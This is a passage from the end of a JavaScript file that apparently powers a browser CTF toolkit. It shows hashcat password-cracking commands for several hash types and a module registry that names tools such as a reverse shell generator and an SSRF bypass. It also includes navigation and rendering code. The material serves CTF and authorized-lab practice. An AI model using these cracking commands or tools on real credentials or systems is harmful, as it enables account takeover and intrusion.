      ["Hashcat Common Modes", "hashcat -m 0    hash.txt rockyou.txt   # MD5\nhashcat -m 100  hash.txt rockyou.txt   # SHA-1\nhashcat -m 1000 hash.txt rockyou.txt   # NTLM\nhashcat -m 1400 hash.txt rockyou.txt   # SHA-256\nhashcat -m 1800 hash.txt rockyou.txt   # sha512crypt\nhashcat -m 3200 hash.txt rockyou.txt   # bcrypt"]
    ];
    el.innerHTML =
      '<h2>23. CTF Cheat Sheets</h2>' +
      '<p class="tk-sub">Copy-ready reference snippets for active CTF sprints and authorized labs.</p>' +
      SHEETS.map(function (s) {
        return '<div class="tk-card"><div class="detect-head" style="margin-bottom:0.35rem;"><strong>' + esc(s[0]) + '</strong>' + btnCopy(s[1], s[0]) + '</div><pre class="tk-out" style="margin:0;">' + esc(s[1]) + '</pre></div>';
      }).join("");
    bindCopies(el);
  }

  /* ---------- Module Registry (23 Modules across 5 Groups) ---------- */
  var GROUPS = [
    { title: "Magic & Triage", items: [
      { id: "magic",   num: "01", name: "36-Layer Magic Decoder", fn: renderMagic },
      { id: "codec",   num: "02", name: "Codec Workbench (19)",   fn: renderCodec },
      { id: "file",    num: "03", name: "File Drop Triage",       fn: renderFile },
      { id: "regex",   num: "04", name: "Regex Flag Hunter",      fn: renderRegex }
    ]},
    { title: "Cryptography", items: [
      { id: "xor",     num: "05", name: "XOR Lab & Cracker",      fn: renderXor },
      { id: "classic", num: "06", name: "Classical Ciphers",      fn: renderClassic },
      { id: "rsa",     num: "07", name: "Mini-RSA Lab",           fn: renderRsa },
      { id: "hash",    num: "08", name: "Hash Lab & Identifier",  fn: renderHash },
      { id: "freq",    num: "09", name: "Frequency & IoC",        fn: renderFreq }
    ]},
    { title: "Web & Pwn", items: [
      { id: "jwt",     num: "10", name: "JWT Inspector & Tamper", fn: renderJwt },
      { id: "ssrf",    num: "11", name: "SSRF IP Bypass",         fn: renderSsrf },
      { id: "urlhdr",  num: "12", name: "URL & Header Auditor",   fn: renderUrlHdr },
      { id: "cyclic",  num: "13", name: "Pwn Cyclic & Offset",    fn: renderCyclic },
      { id: "entropy", num: "14", name: "Password Entropy",       fn: renderEntropy },
      { id: "revshell",num: "15", name: "Reverse Shell Gen",      fn: renderRevShell }
    ]},
    { title: "SOC & Blue Team", items: [
      { id: "loggrep", num: "16", name: "Auth Log Grepper",       fn: renderLogGrep },
      { id: "cvss",    num: "17", name: "CVSS v3.1 Estimator",    fn: renderCvss }
    ]},
    { title: "Data, Ops & Ref", items: [
      { id: "radix",   num: "18", name: "Radix & Endian",         fn: renderRadix },
      { id: "diff",    num: "19", name: "Text / Log Diff",        fn: renderDiff },
      { id: "epoch",   num: "20", name: "Unix Epoch Converter",   fn: renderEpoch },
      { id: "chmod",   num: "21", name: "chmod Calculator",       fn: renderChmod },
      { id: "cidr",    num: "22", name: "Subnet / CIDR",          fn: renderCidr },
      { id: "cheats",  num: "23", name: "CTF Cheat Sheets",       fn: renderCheats }
    ]}
  ];

  var FLAT = [];
  GROUPS.forEach(function (g) { g.items.forEach(function (it) { FLAT.push(it); }); });

  function mount() {
    var nav = document.getElementById("tk-mod-nav");
    var stage = document.getElementById("tk-stage");
    var filter = document.getElementById("tk-mod-filter");
    if (!nav || !stage) return;

    var activeId = "magic";
    try {
      var h = (window.location.hash || "").replace(/^#/, "");
      if (FLAT.some(function (x) { return x.id === h; })) activeId = h;
    } catch (e) {}

    function drawNav(q) {
      q = (q || "").trim().toLowerCase();
      var html = "";
      GROUPS.forEach(function (g) {
        var visible = g.items.filter(function (it) {
          return !q || (it.name + " " + it.num + " " + g.title).toLowerCase().indexOf(q) !== -1;
        });
        if (!visible.length) return;
        html += '<div class="tk-group-title">' + esc(g.title) + '</div>';
        visible.forEach(function (it) {
          html += '<button type="button" class="tk-mod-btn' + (it.id === activeId ? ' active' : '') + '" data-mod="' + it.id + '">' +
            '<span>' + esc(it.name) + '</span><span class="tk-mod-num">' + it.num + '</span></button>';
        });
      });
      nav.innerHTML = html || '<div class="muted small" style="padding:0.5rem;">No modules match.</div>';
      nav.querySelectorAll("[data-mod]").forEach(function (b) {
        b.addEventListener("click", function () { openMod(b.getAttribute("data-mod")); });
      });
    }

    function openMod(id) {
      var mod = FLAT.find(function (x) { return x.id === id; }) || FLAT[0];
      activeId = mod.id;
      try { history.replaceState(null, "", "#" + mod.id); } catch (e) {}
      drawNav(filter ? filter.value : "");
      stage.innerHTML = "";
      mod.fn(stage);
      window.scrollTo({ top: 0, behavior: "smooth" });
    }

    if (filter) filter.addEventListener("input", function () { drawNav(filter.value); });
    openMod(activeId);
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", mount);
  else mount();
})();
